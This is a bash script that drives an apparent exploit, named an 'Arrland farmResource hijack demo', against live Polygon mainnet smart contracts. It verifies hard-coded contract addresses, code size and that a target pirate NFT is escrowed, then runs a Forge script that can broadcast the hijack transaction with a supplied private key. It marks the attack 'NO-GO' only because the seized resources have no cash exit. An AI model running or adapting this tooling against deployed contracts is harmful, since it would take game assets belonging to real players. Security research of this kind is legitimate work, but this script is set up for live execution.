#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"

RPC_URL="${RPC_URL:-https://polygon-bor-rpc.publicnode.com}"
export RPC_URL
REG="0xdAf8728C9eD7CBCCf8E24226B0794943E394f778"
RF="0x2B448C5218c3aABf8517B5B3DE54b0E817231daF"
INH="0xa1B3Afc3e025C617BAc5BF89ed259FDb789d506C"
ISLM="0xa28F15cf6F9E616A8870563325A47765B92a0290"
CONFIRM="YES_I_UNDERSTAND_EX303_NO_GO"
PIRATE_ID="${PIRATE_ID:-487}"

echo "== EX-303 Arrland farmResource hijack demo (NO-GO; dry-run default) =="
CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
if [[ "$CHAIN_ID" != "137" ]]; then echo "ABORT: chain id $CHAIN_ID != 137"; exit 1; fi

RFSIZE=$(( ($(cast code "$RF" --rpc-url "$RPC_URL" | wc -c) - 3) / 2 ))
if [[ "$RFSIZE" != "18416" ]]; then echo "ABORT: ResourceFarming code size $RFSIZE != 18416"; exit 1; fi
RFKEY="$(cast keccak 'IResourceFarming')"
REG_RF="$(cast call "$REG" 'getContractAddress(bytes32)(address)' "$RFKEY" --rpc-url "$RPC_URL" | tr -d '\n')"
if [[ "${REG_RF,,}" != "${RF,,}" ]]; then echo "ABORT: registry IResourceFarming $REG_RF != $RF"; exit 1; fi
ISLMKEY="$(cast keccak 'IIslandManagement')"
REG_ISLM="$(cast call "$REG" 'getContractAddress(bytes32)(address)' "$ISLMKEY" --rpc-url "$RPC_URL" | tr -d '\n')"
if [[ "${REG_ISLM,,}" != "${ISLM,,}" ]]; then echo "ABORT: registry IIslandManagement $REG_ISLM != $ISLM"; exit 1; fi

OWNER="$(cast call "$INH" 'ownerOf(uint256)(address)' "$PIRATE_ID" --rpc-url "$RPC_URL" | tr -d '\n')"
if [[ "${OWNER,,}" != "${RF,,}" ]]; then echo "ABORT: pirate $PIRATE_ID not escrowed in ResourceFarming"; exit 1; fi
FEE="$(cast call 0x83823206c23b3570027050d5da8b18bd1f5c814c 'calculateMaticFee(uint256)(uint256)' 1 --rpc-url "$RPC_URL" | awk '{print $1}')"
if [[ "$FEE" != "50000000000000000" ]]; then echo "ABORT: fee $FEE != 0.05 POL"; exit 1; fi
BAL="$(cast call 0x9E01862A7Ec1865e047834356B19d8E81111C45D 'getTotalResourcesInStorage(address,uint256)(uint256)' "$INH" "$PIRATE_ID" --rpc-url "$RPC_URL" | awk '{print $1}')"
if [[ "$BAL" == "0" ]]; then echo "ABORT: pirate $PIRATE_ID assigned island has zero resources"; exit 1; fi

echo "Preflight OK: chain=137 RF=$RF ISLM=$ISLM pirate=$PIRATE_ID owner=$OWNER feeWei=$FEE islandStorageResources=$BAL"
echo "NOTE: VERDICT NO-GO — resources have no live conversion/market/exit; DO NOT expect profit."

if [[ "${CONFIRM_BROADCAST:-}" == "$CONFIRM" ]]; then
  if [[ -z "${PRIVATE_KEY:-}" ]]; then echo "ABORT: PRIVATE_KEY env var required for broadcast"; exit 2; fi
  if [[ -z "${ISLAND_ID:-}" ]]; then echo "ABORT: ISLAND_ID env var required for broadcast"; exit 2; fi
  echo "WARNING: broadcasting NO-GO demo hijack for pirate $PIRATE_ID using ISLAND_ID=$ISLAND_ID."
  PIRATE_ID="$PIRATE_ID" forge script script/ArrlandFarmResourceHijackDemo.s.sol:ArrlandFarmResourceHijackDemo --rpc-url "$RPC_URL" --broadcast -vvvv
else
  echo "DRY-RUN mode (default). No transaction will be sent."
  echo "To broadcast after reading REPORT.md: CONFIRM_BROADCAST=$CONFIRM PRIVATE_KEY=<env> ISLAND_ID=<owned island> bash submit.sh"
  PIRATE_ID="$PIRATE_ID" forge script script/ArrlandFarmResourceHijackDemo.s.sol:ArrlandFarmResourceHijackDemo --rpc-url "$RPC_URL" -vvv
fi
